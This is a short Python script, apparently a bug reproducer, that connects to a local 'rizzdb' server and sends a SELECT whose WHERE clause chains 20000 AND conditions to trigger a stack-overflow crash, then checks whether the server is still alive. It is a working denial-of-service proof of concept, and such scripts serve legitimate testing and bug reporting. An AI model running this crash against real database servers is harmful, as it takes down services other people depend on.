"""Crashes the whole rizzdb server (stack overflow abort) with a long AND chain in WHERE.
Usage: python3 p0_and_chain_stack_overflow.py [port] [n]"""
import sys, psycopg
port = int(sys.argv[1]) if len(sys.argv) > 1 else 55410
n = int(sys.argv[2]) if len(sys.argv) > 2 else 20000
c = psycopg.connect(host="127.0.0.1", port=port, user="u", password="p", autocommit=True)
c.execute("create table if not exists so_t (id int primary key, a int)")
q = "select 1 from so_t where " + " and ".join(f"id <> {i}" for i in range(n))
try:
    c.execute(q).fetchall(); print("ok")
except Exception as e:
    print("ERR", str(e).splitlines()[0])
try:
    psycopg.connect(host="127.0.0.1", port=port, user="u", password="p").close(); print("server alive")
except Exception as e:
    print("server DOWN:", str(e).splitlines()[0])
